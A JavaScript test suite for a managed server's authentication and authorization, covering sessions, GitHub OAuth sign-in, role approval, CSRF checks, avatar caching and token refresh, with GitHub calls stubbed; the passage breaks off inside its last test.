// The managed server's access control: sessions, GitHub sign-in and tokens,
// and who may read and change what by its routes, asked in process, over a
// database in memory and a stubbed GitHub.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { validateHeaderValue } from 'node:http'
import { Readable } from 'node:stream'
import { createVerify, generateKeyPairSync, randomUUID } from 'node:crypto'
import { join } from 'node:path'
import { DatabaseSync } from 'node:sqlite'
import { setImmediate } from 'node:timers/promises'
import { brotliDecompressSync } from 'node:zlib'

import { prepareWorkspaceImport, runWorkspaceImport } from '../client/managed/workspace-import.js'
import { hashToken, randomToken, safeEqual } from '../server-managed/crypto.ts'
import { openSqliteManagedDb } from '../server-managed/db.ts'
import { endSession, readSession } from '../server-managed/session.ts'
import { OAuthError, buildLoginRedirect, ensureUserAccessToken, handleCallback, refreshUserToken } from '../server-managed/github-oauth.ts'
import { appJwt, collectRepos, githubAppConfigured, installUrl, listInstalledRepos, listUserRepos, mergeRepos, repoAccessToken } from '../server-managed/github-app.ts'
import { bundleIntegrity } from '../server-managed/bundle.ts'
import { createBundleStore } from '../server-managed/bundle-store.ts'
import { filterReportContent } from '../common/managed/report-filter.ts'
import { MAX_TRIAGE_HISTORY, parseTriageEntryPatch } from '../common/managed/triage.ts'
import { defaultScanModels } from '../common/default-scan-models.ts'
import { createGithubIssue, parseIssueContext, prepareGithubIssue } from '../server-managed/github-issues.ts'
import { isIssueOAuthCallback, issueLoginRedirect, issueOAuthCallback } from '../server-managed/github-issue-oauth.ts'
import { sealUpload } from '../common/managed/upload-seal.ts'
import { identity, signInAs, signInGithub } from './_managed-accounts.js'
import { managedCsv, managedCsvIds } from './_managed-csv.js'
import { openDbFile } from './_managed-db-file.js'
import { avatarStore } from './_managed-mutation-safety.js'
import { serverConfig as config, repo, userTokens } from './_managed-repository.js'
import { ask, cookieOf, openDb, routesOf, signIn } from './_managed-server.js'
import { readTeamResponse } from './_team-response.js'
import { tempDir } from './_temp-dir.js'

// One key pair for every test: some verify real signatures, none needs a key of its own.
const { privateKey, publicKey } = generateKeyPairSync('rsa', { modulusLength: 2048, privateKeyEncoding: { type: 'pkcs1', format: 'pem' } })
const appConfig = { ...config, githubAppId: '1', githubAppPrivateKey: privateKey, githubAppSlug: 'app' }
const UUID = /^[0-9a-f-]{36}$/u

const jsonResponse = (body, status = 200) => Promise.resolve(Response.json(body, { status }))

// In-memory BlobStore double for reports and bundles.
function fakeBlobStore() {
  const map = new Map()
  return {
    map,
    put(id, bytes) { map.set(id, bytes); return Promise.resolve(null) },
    get(id) { return Promise.resolve(map.get(id) ?? null) },
    open(id) {
      const bytes = map.get(id)
      return Promise.resolve(bytes ? { size: bytes.length, stream: Readable.from([bytes]) } : null)
    },
    delete(id) { map.delete(id); return Promise.resolve() },
  }
}

// The server over `db`, its stores in memory unless `deps` gives them: what
// it answers a request, one with a body a POST unless `method` says.
function serverOf(db, deps) {
  const handler = routesOf(db, { config, avatarStore: avatarStore(), reportStore: fakeBlobStore(), bundleStore: createBundleStore(fakeBlobStore(), fakeBlobStore()), ...deps })
  // The routes destroy a request over the size limit.
  const routes = (req, res) => handler(Object.assign(req, { destroy() {} }), res)
  return async (url, { body, method = body === undefined ? 'GET' : 'POST', ...options } = {}) => {
    const answer = await ask(routes, url, { body, method, ...options })
    for (const [name, value] of Object.entries(answer.headers)) validateHeaderValue(name, value)
    return answer
  }
}

// What a team's member sees, besides the findings of the code itself.
const seesAll = { dependencies: true, security: true }
const seesNeither = { dependencies: false, security: false }
const seesDependencies = { dependencies: true, security: false }
const seesSecurity = { dependencies: false, security: true }

// One finding of the code itself, one of a dependency and one about security.
const ownDepSec = [
  { id: 'own', file: 'src/a.js' },
  { id: 'dep', file: 'node_modules/x/y.js' },
  { id: 'sec', file: 'src/b.js', security: true },
]

const connected = { ...repo, repoId: 7, fullName: 'o/r' }
const otherRepo = { ...repo, repoId: 8, fullName: 'o/other' }

// A team given `path` of a repository where one is named, its `members` each a session and what they see: its id.
async function addTeam(db, name, repoId, path, ...members) {
  const id = randomUUID()
  await db.createTeam(id, name, Date.now())
  if (repoId != null) await db.setTeamRepo(id, repoId, path)
  for (const [session, sees] of members) await db.setTeamMember(id, session.userId, sees)
  return id
}

// The headers an upload names its repository, and its directory there, by.
const at = (repoId, directory) => ({ 'x-repo-id': String(repoId), ...directory == null ? {} : { 'x-repo-directory': directory } })

// A published report's row, and a report of `content` on repository 7, its bytes stored: its id.
const reportRow = fields => ({ id: randomUUID(), filename: 'scan.json', contentType: 'application/json', byteSize: 5, sha256: 'x', uploadedBy: null,
  repoId: null, bundleId: null, bundleIntegrity: null, visible: true, ...fields })
async function addReport(db, store, content, fields, now = Date.now()) {
  const bytes = Buffer.from(JSON.stringify(content))
  const report = reportRow({ byteSize: bytes.length, sha256: randomUUID(), repoId: 7, ...fields })
  await db.insertReport(report, now)
  await store.put(report.id, bytes)
  return report.id
}

test('crypto: random tokens are unique 43-char base64url; hashing is deterministic; compare is exact', () => {
  assert.notEqual(randomToken(), randomToken())
  assert.match(randomToken(), /^[A-Za-z0-9_-]{43}$/u)
  assert.equal(hashToken('x'), hashToken('x'))
  assert.notEqual(hashToken('x'), hashToken('y'))
  assert.ok(safeEqual('abc', 'abc'))
  assert.ok(!safeEqual('abc', 'abd'))
  assert.ok(!safeEqual('abc', 'ab'))
})

test('getUser: one user by id, as listUsers has them, none for an id no user has', async (t) => {
  const db = openDb(t)
  const userId = await db.upsertUser(identity(42, 'octocat', 'Octo'), 1_000)
  await db.setUserRole(userId, 'triage')
  assert.deepEqual({ ...await db.getUser(userId) }, { id: userId, login: 'octocat', name: 'Octo', avatarUrl: null, role: 'triage' })
  const [listed] = await db.listUsers()
  assert.deepEqual([listed.id, listed.login, listed.role], [userId, 'octocat', 'triage'])
  assert.equal(await db.getUser('missing'), null)
})

test('last seen: session activity is independent of identity, role, and token updates', async (t) => {
  const db = openDb(t)
  const now = 1_000_000
  const user = identity(42, 'octocat')
  const userId = await db.upsertUser(user, now)
  const lastSeen = async () => (await db.listUsers()).find((u) => u.id === userId).lastSeenAt
  assert.equal(await lastSeen(), null, 'creating an identity alone is not evidence of a session')
  const cookie = cookieOf(await signIn(db, 'octocat', { githubUserId: 42, now: now + 100 }))
  assert.equal(await lastSeen(), now + 100)
  await db.setUserRole(userId, 'triage')
  await db.setUserTokens(userId, { ...userTokens, accessToken: 'background-refresh' })
  await db.upsertUser({ ...user, name: 'Updated name' }, now + 200)
  assert.equal(await lastSeen(), now + 100, 'user mutations do not imply presence')
  assert.ok(await readSession(config, db, cookie, now + 300))
  assert.equal(await lastSeen(), now + 300, 'authenticated reads advance presence')
  await readSession(config, db, cookie, now + 250)
  assert.equal(await lastSeen(), now + 300, 'an older request cannot move presence backwards')
  assert.equal(await readSession(config, db, 'sid=missing', now + 400), null)
  assert.equal(await readSession(config, db, cookie, now + config.sessionTtlMs + 200), null)
  assert.equal(await lastSeen(), now + 300, 'invalid and expired sessions do not count')
  await endSession(config, db, cookie)
  assert.equal(await readSession(config, db, cookie, now + 500), null)
  assert.equal(await lastSeen(), now + 300, 'revoked sessions do not count')
  assert.equal((await db.listUsers())[0].lastActivityAt, null, 'reads do not create write activity')
})

test('last seen migration: only known session creation is backfilled, and reopening preserves presence', async (t) => {
  const file = await openDbFile(t)
  let { db } = file
  const known = await db.upsertUser(identity(1, 'known'), 100)
  const unknown = await db.upsertUser(identity(2, 'unknown'), 100)
  await db.createSession({ id: 'known-session', userId: known, csrfToken: 'csrf', expiresAt: 1000 }, 200)
  await db.createSession({ id: 'earlier-session', userId: known, csrfToken: 'csrf', expiresAt: 1000 }, 150)
  await db.setUserRole(unknown, 'view')
  // The pre-migration schema, its session data kept.
  db = await file.reopen(legacy => { legacy.exec('ALTER TABLE managed_user DROP COLUMN last_seen_at') })
  const lastSeen = async id => (await db.listUsers()).find((u) => u.id === id).lastSeenAt
  assert.equal(await lastSeen(known), 200)
  assert.equal(await lastSeen(unknown), null)
  await db.sessionWithUser('known-session', 300)
  await db.deleteExpiredSessions(2000)
  db = await file.reopen()
  assert.equal(await lastSeen(known), 300)
})

test('an upgrade cut short between adding a column and filling it from what was there fills it on the next open', async t => {
  const path = join(await tempDir(t), 'managed.sqlite')
  let db = openSqliteManagedDb(path)
  t.after(() => db.close())
  const user = await db.upsertUser(identity(1, 'ann', 'Ann'), 100)
  await db.createSession({ id: 'session', userId: user, csrfToken: 'csrf', expiresAt: 1000 }, 200)
  await db.insertReport({ id: 'report', filename: 'r.json', contentType: 'application/json', byteSize: 1, sha256: 'x', uploadedBy: user, repoId: null, visible: true }, 100)
  for (const [table, column, filled] of [['managed_user', 'github_name', 'Ann'], ['managed_user', 'last_seen_at', 200], ['managed_report', 'visible', 1]]) {
    await db.close()
    const raw = new DatabaseSync(path)
    raw.exec(`ALTER TABLE ${table} DROP COLUMN ${column}`)
    raw.close()
    const mocks = ['exec', 'prepare'].map(method => {
      const real = DatabaseSync.prototype[method]
      return t.mock.method(DatabaseSync.prototype, method, function (sql) {
        if (sql.startsWith(`UPDATE ${table} SET ${column} = `)) throw new Error('cut short')
        return real.call(this, sql)
      })
    })
    assert.throws(() => openSqliteManagedDb(path), /cut short/u)
    for (const { mock } of mocks) mock.restore()
    db = openSqliteManagedDb(path)
    const read = new DatabaseSync(path)
    assert.equal(read.prepare(`SELECT ${column} AS value FROM ${table}`).get().value, filled, column)
    read.close()
  }
})

test('session: create → read → expire → end', async t => {
  const db = openDb(t)
  const now = Date.now()
  const session = await signIn(db, 'octocat', { now })
  const cookie = cookieOf(session)
  assert.ok(cookie.startsWith('sid='))

  const s = await readSession(config, db, cookie, now)
  assert.match(s.user.id, UUID)
  assert.equal(s.user.login, 'octocat')
  assert.equal(s.session.csrfToken, session.csrfToken)

  assert.equal(await readSession(config, db, 'sid=nope', now), null)
  assert.equal(await readSession(config, db, cookie, now + config.sessionTtlMs + 1), null)

  await endSession(config, db, cookie)
  assert.equal(await readSession(config, db, cookie, now), null)
})

test('db: without initial-admin configuration, all new users start with none and re-login preserves assigned roles', async t => {
  const db = openDb(t)
  const now = Date.now()
  const first = await signIn(db, 'alice', { now })
  const second = await signIn(db, 'bob', { githubUserId: 2, now: now + 1000 })
  const roleOf = async session => (await readSession(config, db, cookieOf(session), now)).user.role
  assert.equal(await roleOf(first), 'none')
  assert.equal(await roleOf(second), 'none')
  await db.setUserRole(first.userId, 'admin')

  // Login preserves operator/admin approval; identity changes cannot grant a role.
  await signIn(db, 'alice2', { now: now + 2000 })
  assert.equal(await roleOf(first), 'admin')

  assert.equal(await db.setUserRole(second.userId, 'triage'), true)
  assert.equal(await roleOf(second), 'triage')
  assert.equal(await db.setUserRole('00000000-0000-4000-8000-000000000000', 'view'), false)

  await db.setTriage('activity-finding', { color: 'red' }, second.userId, 'bob', now + 3000)

  const users = await db.listUsers()
  assert.deepEqual(users.map((u) => [u.login, u.role]), [['alice2', 'admin'], ['bob', 'triage']])
  assert.equal(users.find((u) => u.login === 'bob').lastActivityAt, now + 3000)
})

test('a request is tracked, the work it returns, so the database outlives it', async t => {
  const tracked = []
  const routes = routesOf(openDb(t), { track(work) { tracked.push(work) } })
  let work
  await ask((req, res) => (work = routes(req, res)), '/api/admin/users')
  assert.equal(tracked.length, 1)
  assert.equal(tracked[0], work)
})

test('GET /api/admin/scan/models: managed users receive the same starting catalogue as the UI', async t => {
  const db = openDb(t), path = '/api/admin/scan/models', request = serverOf(db)
  const { alice, bob, cy } = await signInAs(db, { alice: 'admin', bob: 'manage', cy: 'none' })
  assert.equal((await request('/api/admin/models', { session: alice })).status, 404)
  assert.equal((await request(path, { session: cy })).status, 403)
  assert.equal((await request(path, { session: alice, method: 'POST', csrf: null })).status, 405)
  const { status, body } = await request(path, { session: bob })
  assert.equal(status, 200)
  assert.deepEqual(body, defaultScanModels())
  assert.equal(body.defaultModel, 'anthropic/claude-opus-5.6')
  assert.ok(body.models.some((model) => model.id === 'openai/gpt-6.2-astra-pro' && model.efforts.includes('max')))
})

test('GET /api/admin/users: admin-only (401 unauth, 403 non-admin, 200 admin)', async t => {
  const db = openDb(t), request = serverOf(db)
  const { alice, bob } = await signInAs(db, { alice: 'admin', bob: 'none' })
  assert.equal((await request('/api/admin/users')).status, 401)
  assert.equal((await request('/api/admin/users', { session: bob })).status, 403)
  const ok = await request('/api/admin/users', { session: alice })
  assert.equal(ok.status, 200)
  assert.equal(ok.body.users.length, 2)
})

test('POST /api/admin/set-role: admin-only mutation, CSRF, not-self', async t => {
  const db = openDb(t), request = serverOf(db)
  const { alice, bob } = await signInAs(db, { alice: 'admin', bob: 'none' })
  const setRole = async (session, user, role, csrf) => (await request('/api/admin/set-role', { session, csrf, body: { userId: user.userId, role } })).status
  assert.equal(await setRole(bob, alice, 'none'), 403)
  assert.equal(await setRole(alice, bob, 'view', null), 403, 'CSRF missing')
  assert.equal(await setRole(alice, alice, 'view'), 403, 'an admin cannot change their own role')
  assert.equal(await setRole(alice, bob, 'wizard'), 400)
  assert.equal(await setRole(alice, bob, 'triage'), 200)
  assert.equal((await readSession(config, db, cookieOf(bob), Date.now())).user.role, 'triage')
})

test('GET /api/avatar/<id>: approved users may fetch avatars (401 unauth, 404 missing), kept by the browser a while and asked again by their ETag', async t => {
  const avatars = avatarStore(), db = openDb(t), request = serverOf(db, { avatarStore: avatars })
  const session = await signIn(db, 'alice', { role: 'view' })
  await avatars.put(session.userId, 'image/png', Buffer.from([1, 2, 3]))
  const path = `/api/avatar/${session.userId}`
  assert.equal((await request(path)).status, 401)
  const own = await request(path, { session })
  assert.equal(own.status, 200)
  assert.equal(own.headers['cache-control'], 'private, max-age=300, stale-while-revalidate=86400', 'a user\'s kept five minutes, then shown while asked again')
  assert.match(own.headers['etag'], /^"[\w-]{22}"$/u)
  // Asked again by the image kept: unchanged, none sent; another, sent.
  const kept = await request(path, { session, headers: { 'if-none-match': `"other", W/${own.headers['etag']}` } })
  assert.deepEqual([kept.status, kept.body, kept.headers['etag'], kept.headers['cache-control']], [304, '', own.headers['etag'], own.headers['cache-control']])
  assert.equal((await request(path, { session, headers: { 'if-none-match': '*' } })).status, 304, 'any image kept, by the wildcard')
  await avatars.put(session.userId, 'image/png', Buffer.from([4, 5]))
  const changed = await request(path, { session, headers: { 'if-none-match': own.headers['etag'] } })
  assert.equal(changed.status, 200)
  assert.notEqual(changed.headers['etag'], own.headers['etag'])
  assert.equal((await request(path, { headers: { 'if-none-match': changed.headers['etag'] } })).status, 401, 'access asked first')
  assert.equal((await request('/api/avatar/00000000-0000-4000-8000-000000000000', { session })).status, 404)
})

test('GET /api/avatar/app-<id>: a listed GitHub App\'s avatar, fetched from GitHub once and kept; no other app\'s', async t => {
  const avatars = avatarStore(), db = openDb(t), request = serverOf(db, { avatarStore: avatars })
  const session = await signIn(db, 'alice', { role: 'view' })
  const fetched = []
  t.mock.method(globalThis, 'fetch', (input, options) => {
    fetched.push([String(input), options?.redirect])
    return Promise.resolve(new Response(Buffer.from([7, 7]), { headers: { 'content-type': 'image/jpeg' } }))
  })
  const reads = t.mock.method(avatars, 'get').mock
  assert.equal((await request('/api/avatar/app-3115942')).status, 401)
  for (const [count, why] of [[2, 'read, fetched, read again'], [1, 'one kept is read once']]) {
    reads.resetCalls()
    const res = await request('/api/avatar/app-3115942', { session })
    assert.deepEqual([res.status, res.headers['content-type'], [...res.bytes]], [200, 'image/jpeg', [7, 7]])
    assert.equal(reads.callCount(), count, why)
    assert.equal(res.headers['cache-control'], 'private, max-age=86400', 'a public mark kept by the browser a day')
  }
  assert.deepEqual(fetched, [['https://avatars.githubusercontent.com/in/3115942', 'manual']], 'fetched once, redirects not followed')
  assert.equal((await request('/api/avatar/app-1', { session })).status, 404, 'an app not listed is not fetched')
  assert.equal(fetched.length, 1)
  // Copilot, known by its GitHub account, by the mark the app draws itself:
  // its account's avatar is not fetched, nor is any account's not listed.
  assert.equal((await request('/api/avatar/user-198982749', { session })).status, 404)
  assert.equal((await request('/api/avatar/user-1', { session })).status, 404, 'an account not listed is not fetched')
  assert.equal(fetched.length, 1)
})

test('buildLoginRedirect: GitHub authorize URL with a matching state cookie', () => {
  const redirect = buildLoginRedirect(config)
  const u = new URL(redirect.location)
  assert.equal(u.origin + u.pathname, 'https://github.com/login/oauth/authorize')
  assert.equal(u.searchParams.get('client_id'), 'cid')
  assert.equal(u.searchParams.get('redirect_uri'), config.oauthCallbackUrl)
  assert.equal(u.searchParams.get('scope'), null) // GitHub App user-auth: no scope
  const state = u.searchParams.get('state')
  assert.ok(state)
  assert.equal(cookieOf(redirect), `dvstate=${state}`)
})

// GitHub's return to the callback, by default with the state the sign-in was
// sent with, and who the session it starts is.
const callback = (deps, stateCookie = 'dvstate=state') => handleCallback(new URLSearchParams({ code: 'code', state: 'state' }), stateCookie, { config, ...deps })
const cookieFrom = ({ setCookies }) => cookieOf({ setCookie: setCookies.find(value => value.startsWith('sid=')) })
const signedIn = async (db, result, now = Date.now()) => (await readSession(config, db, cookieFrom(result), now)).user

test('handleCallback: valid state mints a session for the GitHub identity', async t => {
  const db = openDb(t)
  const result = await callback({ db, fetchImpl: signInGithub({
    token: { access_token: 'gho_x', token_type: 'bearer', scope: 'read:user' },
    user: { id: 7, login: 'mona', name: 'Mona', avatar_url: 'http://a/b' },
  }) })
  assert.equal(result.location, '/')
  const user = await signedIn(db, result)
  assert.match(user.id, UUID)
  assert.equal(user.login, 'mona')
  assert.equal(user.role, 'none', 'even the first OAuth login requires approval')
})

test('OAuth initial admin requires the configured GitHub ID and no other users', async t => {
  for (const initialAdminGithubId of [null, 7, 8]) {
    const db = openDb(t)
    const cfg = { ...config, initialAdminGithubId }
    const login = async (id, name) => signedIn(db, await callback({ config: cfg, db, fetchImpl: signInGithub({ user: { id, login: name } }) }))
    const first = await login(7, 'alice')
    assert.equal(first.role, initialAdminGithubId === 7 ? 'admin' : 'none')
    // Matching the login name does not match the immutable numeric identity.
    assert.equal((await login(8, 'alice')).role, 'none', 'a later user is never auto-promoted, even when allowlisted')
    await db.setUserRole(first.id, 'none')
    cfg.initialAdminGithubId = 7
    assert.equal((await login(7, 'renamed')).role, 'none', 'configured identity cannot undo revocation')
    cfg.initialAdminGithubId = 9
    assert.equal((await login(9, 'new-admin-candidate')).role, 'none', 'changing configuration cannot promote a new user in a populated DB')
  }
})

test('OAuth login recovers an initial administrator configured after their first sign-in', async t => {
  const db = openDb(t)
  const cfg = { ...config, initialAdminGithubId: null }
  const deps = { config: cfg, db, fetchImpl: signInGithub({ user: { id: 7, login: 'owner' } }) }
  const read = async result => (await readSession(cfg, db, cookieFrom(result), Date.now())).user
  const login = await callback(deps)
  const first = await read(login)
  assert.equal(first.role, 'none')

  cfg.initialAdminGithubId = 7
  await assert.rejects(callback(deps, 'dvstate=wrong'), OAuthError)
  await assert.rejects(callback({ ...deps, fetchImpl: signInGithub({ token: { error: 'bad_verification_code' } }) }), OAuthError)
  assert.equal((await read(login)).role, 'none', 'configuration, failed login, and session reads do not promote')

  const recovered = await read(await callback(deps))
  assert.equal(recovered.id, first.id)
  assert.equal(recovered.role, 'admin')
})

test('handleCallback: caches the user avatar through the store, keyed by uuid', async t => {
  const avatars = avatarStore(), db = openDb(t)
  const fetchImpl = signInGithub({ user: { id: 9, login: 'ava', name: 'Ava', avatar_url: 'https://avatars.githubusercontent.com/u/9?v=4' }, avatar: 'png' })
  const user = await signedIn(db, await callback({ db, avatarStore: avatars, fetchImpl }))
  assert.match(user.id, UUID)
  assert.deepEqual([...avatars.map], [[user.id, { contentType: 'image/png', bytes: Buffer.from('png') }]])
})

test('handleCallback: state mismatch is refused (400, no GitHub call)', async t => {
  const fetchImpl = t.mock.fn(() => jsonResponse({}))
  await assert.rejects(callback({ db: openDb(t), fetchImpl }, 'dvstate=other'), (e) => e instanceof OAuthError && e.status === 400)
  assert.equal(fetchImpl.mock.callCount(), 0, 'CSRF check fails before any GitHub call')
})

test('handleCallback: GitHub refusing the code surfaces as 502', async t => {
  const fetchImpl = signInGithub({ token: { error: 'bad_verification_code' } })
  await assert.rejects(callback({ db: openDb(t), fetchImpl }), (e) => e instanceof OAuthError && e.status === 502)
})

test('github-app: installUrl builds from the optional slug (null when unset)', () => {
  assert.equal(installUrl(config), null)
  assert.equal(installUrl({ ...config, githubAppSlug: 'my-app' }), 'https://github.com/apps/my-app/installations/new')
})

test('github-app: appJwt is a verifiable RS256 JWT; githubAppConfigured needs id + key', () => {
  const now = 1_700_000_000_000
  const [h, p, sig] = appJwt('appid-9', privateKey, now).split('.')
  assert.deepEqual(JSON.parse(Buffer.from(h, 'base64url').toString('utf8')), { alg: 'RS256', typ: 'JWT' })
  const payload = JSON.parse(Buffer.from(p, 'base64url').toString('utf8'))
  assert.equal(payload.iss, 'appid-9')
  assert.ok(payload.exp - payload.iat <= 600, 'lifetime within GitHub 10-min cap')
  assert.ok(createVerify('RSA-SHA256').update(`${h}.${p}`).verify(publicKey, Buffer.from(sig, 'base64url')), 'signature verifies')

  // The separate repositories App is "configured" only with id AND key.
  assert.equal(githubAppConfigured(config), false)
  assert.equal(githubAppConfigured({ ...config, githubAppId: '1' }), false)
  assert.equal(githubAppConfigured({ ...config, githubAppId: '1', githubAppPrivateKey: privateKey }), true)
})

test('mergeRepos: unions sources, dedupes by full name, sorts (later source wins)', () => {
  const pub = [{ fullName: 'o/zeta', private: false, htmlUrl: '' }, { fullName: 'o/alpha', private: false, htmlUrl: '' }]
  const priv = [{ fullName: 'o/alpha', private: true, htmlUrl: '' }, { fullName: 'o/beta', private: true, htmlUrl: '' }]
  const merged = mergeRepos(pub, priv)
  assert.deepEqual(merged.map((r) => r.fullName), ['o/alpha', 'o/beta', 'o/zeta'])
  assert.equal(merged.find((r) => r.fullName === 'o/alpha').private, true)
})

// A repository as GitHub lists it.
const listed = (id, fullName, more) => ({ id, full_name: fullName, private: true, html_url: `https://github.com/${fullName}`, ...more })

test('listInstalledRepos: aggregates the separate App\'s installations, skips archived', async () => {
  const calls = []
  const fetchImpl = (url, opts) => {
    const u = String(url)
    calls.push(`${opts?.method ?? 'GET'} ${u}`)
    if (u.endsWith('/app/installations?per_page=100&page=1')) return jsonResponse([{ id: 11 }, { id: 22 }])
    if (u.includes('/app/installations/11/access_tokens')) return jsonResponse({ token: 'tok-11' })
    if (u.includes('/app/installations/22/access_tokens')) return jsonResponse({ token: 'tok-22' })
    if (u.includes('/installation/repositories')) {
      const repos = opts.headers.authorization === 'Bearer tok-11' ? [listed(1, 'o/zeta'), listed(2, 'o/alpha')]
        // install 22 re-sees alpha (dupe), adds beta, and an archived repo to skip
        : [listed(2, 'o/alpha'), listed(3, 'o/beta'), listed(4, 'o/old', { archived: true })]
      return jsonResponse({ total_count: repos.length, repositories: repos })
    }
    return jsonResponse({}, 404)
  }
  const repos = await listInstalledRepos(appConfig, fetchImpl)
  assert.deepEqual(repos.map((r) => r.fullName), ['o/alpha', 'o/beta', 'o/zeta']) // o/old archived-skipped
  // One installation-token mint per installation; not configured → empty + no calls.
  assert.equal(calls.filter((c) => c.startsWith('POST')).length, 2)
  assert.deepEqual(await listInstalledRepos(config, fetchImpl), [])
})

test('listUserRepos: paginates GET /user/repos, dedupes + sorts (read-only)', async t => {
  const calls = []
  t.mock.method(globalThis, 'fetch', (url, opts) => {
    const u = String(url)
    calls.push(`${opts?.method ?? 'GET'} ${u}`)
    assert.equal(new Headers(opts.headers).get('authorization'), 'Bearer utok')
    const page = new URL(u).searchParams.get('page')
    // Full first page (length === per_page) → a second page is fetched.
    if (page === '1') return jsonResponse(Array.from({ length: 100 }, (_, i) => listed(i + 1, `o/r${String(i).padStart(3, '0')}`, { private: false })))
    // Short second page → stop; re-sends r000 (dupe), a later name, + an
    // archived repo that must be excluded.
    if (page === '2') return jsonResponse([listed(201, 'o/zeta', { private: false }), listed(1, 'o/r000'), listed(202, 'o/old', { private: false, archived: true })])
    return jsonResponse([])
  })
  const repos = await listUserRepos('utok')
  // 100 from page 1 + zeta from page 2; r000 deduped, o/old archived-skipped.
  assert.equal(repos.length, 101)
  assert.equal(repos[0].fullName, 'o/r000')
  assert.equal(repos.at(-1).fullName, 'o/zeta')
  assert.ok(!repos.some((r) => r.fullName === 'o/old'), 'archived repo excluded')
  assert.equal(repos.find((r) => r.fullName === 'o/r000').private, true) // last page wins
  // Stopped after the short 2nd page (no page 3); GET-only, no writes.
  assert.equal(calls.length, 2)
  assert.ok(calls.every((c) => c.startsWith('GET')))
})

test('db: selectRepo upserts (keeps added_at/by), listSelectedRepos reads, deleteRepo removes', async t => {
  const db = openDb(t)
  const addedBy = await db.upsertUser(identity(1, 'alice'), 1000)
  const selected = { ...repo, repoId: 42, fullName: 'o/repo', private: true, installationId: 7, htmlUrl: 'https://github.com/o/repo', addedBy }
  await db.selectRepo(selected, 2000)
  assert.deepEqual(await db.listSelectedRepos(), [{ ...selected, cachedDefaultBranch: null, addedAt: 2000 }])
  // Re-select refreshes the mutable context (rename, now public, no install) but
  // keeps the original added_at (audit).
  await db.selectRepo({ ...selected, fullName: 'o/renamed', private: false, installationId: null, defaultBranch: 'dev', htmlUrl: 'https://github.com/o/renamed' }, 5000)
  const rows = await db.listSelectedRepos()
  assert.equal(rows.length, 1)
  assert.deepEqual([rows[0].fullName, rows[0].private, rows[0].installationId, rows[0].addedAt], ['o/renamed', false, null, 2000])
  assert.equal(await db.deleteRepo(42), true)
  assert.equal(await db.deleteRepo(42), false) // already gone → false
  assert.deepEqual(await db.listSelectedRepos(), [])
})

test('collectRepos: merges public + private (install-tagged); tokenMissing without a user token', async t => {
  const fetchImpl = (url) => {
    const u = String(url)
    if (u.includes('/user/repos')) return jsonResponse([listed(1, 'o/pub', { private: false, default_branch: 'main' })])
    if (u.endsWith('/app/installations?per_page=100&page=1')) return jsonResponse([{ id: 9 }])
    if (u.includes('/access_tokens')) return jsonResponse({ token: 'tok' })
    if (u.includes('/installation/repositories')) return jsonResponse({ total_count: 1, repositories: [listed(2, 'o/priv', { default_branch: 'release' })] })
    return jsonResponse({}, 404)
  }
  t.mock.method(globalThis, 'fetch', fetchImpl)
  const out = await collectRepos(appConfig, 'user-token', fetchImpl)
  assert.equal(out.tokenMissing, false)
  // Both sources, sorted; private carries its installation id + default branch.
  assert.deepEqual(out.repositories.map((r) => [r.fullName, r.private, r.installationId, r.defaultBranch]),
    [['o/priv', true, 9, 'release'], ['o/pub', false, null, 'main']])
  // No user token → public skipped + tokenMissing, but private still lists.
  const noTok = await collectRepos(appConfig, null, fetchImpl)
  assert.equal(noTok.tokenMissing, true)
  assert.deepEqual(noTok.repositories.map((r) => r.fullName), ['o/priv'])
})

test('repoAccessToken: installation id → installation token; null for public/unconfigured', async () => {
  const fetchImpl = (url, opts) => (String(url).includes('/app/installations/7/access_tokens') && opts?.method === 'POST'
    ? jsonResponse({ token: 'inst-tok' })
    : jsonResponse({}, 404))
  assert.equal(await repoAccessToken(appConfig, 7, fetchImpl), 'inst-tok') // private repo → installation token
  assert.equal(await repoAccessToken(appConfig, null, fetchImpl), null) // public repo → no token needed
  assert.equal(await repoAccessToken(config, 7, fetchImpl), null) // App not configured
})

test('refreshUserToken: posts grant_type=refresh_token, parses the new token set', async () => {
  const now = 1_700_000_000_000
  const fetchImpl = (url, opts) => {
    assert.match(String(url), /login\/oauth\/access_token/u)
    const sent = JSON.parse(opts.body)
    assert.equal(sent.grant_type, 'refresh_token')
    assert.equal(sent.refresh_token, 'r-old')
    return jsonResponse({ access_token: 'a-new', refresh_token: 'r-new', expires_in: 28800 })
  }
  const t = await refreshUserToken(config, 'r-old', now, fetchImpl)
  assert.deepEqual(t, { accessToken: 'a-new', refreshToken: 'r-new', expiresAt: now + 28800 * 1000 })
})

// A signed-in user's stored tokens, and their access token as asked for now.
async function tokenFixture(t) {
  const db = openDb(t), now = Date.now()
  const { userId } = await signIn(db, 'alice', { now })
  return { now, store: tokens => db.setUserTokens(userId, tokens), stored: () => db.getUserTokens(userId),
    token: fetchImpl => ensureUserAccessToken(config, db, userId, now, fetchImpl) }
}

test('ensureUserAccessToken: valid passthrough, refresh when expired, null when unrefreshable', async t => {
  const f = await tokenFixture(t)
  assert.equal(await f.token(), null, 'no token stored')

  await f.store({ accessToken: 'fresh', refreshToken: null, expiresAt: null })
  assert.equal(await f.token(() => { throw new Error('no fetch') }), 'fresh')

  // Expired + refresh token → refreshed and re-persisted.
  await f.store({ accessToken: 'old', refreshToken: 'r1', expiresAt: f.now - 1 })
  assert.equal(await f.token(() => jsonResponse({ access_token: 'new', refresh_token: 'r2', expires_in: 3600 })), 'new')
  const stored = await f.stored()
  assert.deepEqual([stored.accessToken, stored.refreshToken, stored.expiresAt], ['new', 'r2', f.now + 3600 * 1000])

  // Expired with NO refresh token → null (caller prompts re-login).
  await f.store({ accessToken: 'old2', refreshToken: null, expiresAt: f.now - 1 })
  assert.equal(await f.token(), null)
})

test('ensureUserAccessToken: concurrent calls with an expired token share one refresh', async t => {
  const f = await tokenFixture(t)
  await f.store({ accessToken: 'old', refreshToken: 'r1', expiresAt: f.now - 1 })

  // GitHub rotates refresh tokens: a spent one is refused with bad_refresh_token.
  const spent = new Set()
  const held = Promise.withResolvers()
  const refreshFetch = async (_url, opts) => {
    const used = JSON.parse(opts.body).refresh_token
    if (spent.has(used)) return jsonResponse({ error: 'bad_refresh_token' })
    spent.add(used)
    await held.promise
    return jsonResponse({ access_token: 'new', refresh_token: 'r2', expires_in: 28800 })
  }
  // Hold GitHub's answer until every call has found the token expired.
  const calls = [1, 2, 3].map(() => f.token(refreshFetch))
  await setImmediate()
  held.resolve()
  assert.deepEqual(await Promise.all(calls), ['new', 'new', 'new'])
  assert.deepEqual([...spent], ['r1'])
  const stored = await f.stored()
